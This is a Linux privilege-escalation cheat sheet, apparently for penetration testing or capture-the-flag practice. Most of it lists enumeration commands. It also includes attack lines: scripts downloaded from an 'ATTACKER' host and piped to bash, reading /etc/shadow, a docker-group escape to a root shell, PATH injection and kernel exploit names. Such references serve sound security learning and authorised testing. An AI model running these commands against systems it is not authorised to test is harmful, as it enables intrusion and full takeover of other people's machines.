# Linux Privilege Escalation

## Automated Tools
```bash
# Linpeas
curl http://ATTACKER/linpeas.sh | bash
wget http://ATTACKER/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && /tmp/linpeas.sh

# LinEnum
curl http://ATTACKER/LinEnum.sh | bash

# linux-exploit-suggester
./linux-exploit-suggester.sh
```

## Manual Enumeration

### System Info
```bash
uname -a
cat /etc/os-release
cat /proc/version
hostname
```

### Users & Groups
```bash
id
whoami
cat /etc/passwd
cat /etc/group
cat /etc/shadow  # if readable
last
w
```

### SUID/SGID Binaries
```bash
find / -perm -4000 -type f 2>/dev/null  # SUID
find / -perm -2000 -type f 2>/dev/null  # SGID
find / -perm -6000 -type f 2>/dev/null  # Both

# Check on GTFOBins: https://gtfobins.github.io/
```

### Capabilities
```bash
getcap -r / 2>/dev/null

# Dangerous capabilities:
# cap_setuid - change UID
# cap_dac_override - bypass file permissions
# cap_net_raw - raw sockets
```

### Sudo Permissions
```bash
sudo -l

# Common exploitable entries:
# (ALL) NOPASSWD: /usr/bin/vim
# (ALL) NOPASSWD: /usr/bin/find
# (ALL) NOPASSWD: /usr/bin/python3
# (ALL) NOPASSWD: /usr/bin/env
```

### Cron Jobs
```bash
cat /etc/crontab
ls -la /etc/cron.d/
ls -la /etc/cron.daily/
cat /var/spool/cron/crontabs/*
systemctl list-timers

# Look for writable scripts run by root
```

### Writable Files & Directories
```bash
find / -writable -type f 2>/dev/null | grep -v proc
find / -writable -type d 2>/dev/null
find / -name "*.sh" -writable 2>/dev/null
```

### Network Info
```bash
ss -tulnp
netstat -tulnp
ip addr
ip route
cat /etc/hosts
arp -a
```

### Running Processes
```bash
ps aux
ps -ef
# Look for processes running as root
ps aux | grep root
```

### Kernel Exploits
```bash
uname -r
# Search: searchsploit linux kernel <version>

# Common kernel exploits:
# DirtyCow - CVE-2016-5195 (< 4.8.3)
# DirtyPipe - CVE-2022-0847 (5.8 - 5.16.11)
```

### Docker Group
```bash
id | grep docker
# If in docker group:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### Path Injection
```bash
# If a SUID binary calls another binary without full path
echo '/bin/bash' > /tmp/targetbinary
chmod +x /tmp/targetbinary
export PATH=/tmp:$PATH
# Run the SUID binary
```

### Shared Library Hijacking
```bash
# Check for missing libraries
strace <binary> 2>&1 | grep "No such file"
# If writable library path exists, create malicious .so
```

## Resources
- GTFOBins: https://gtfobins.github.io/
- PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md
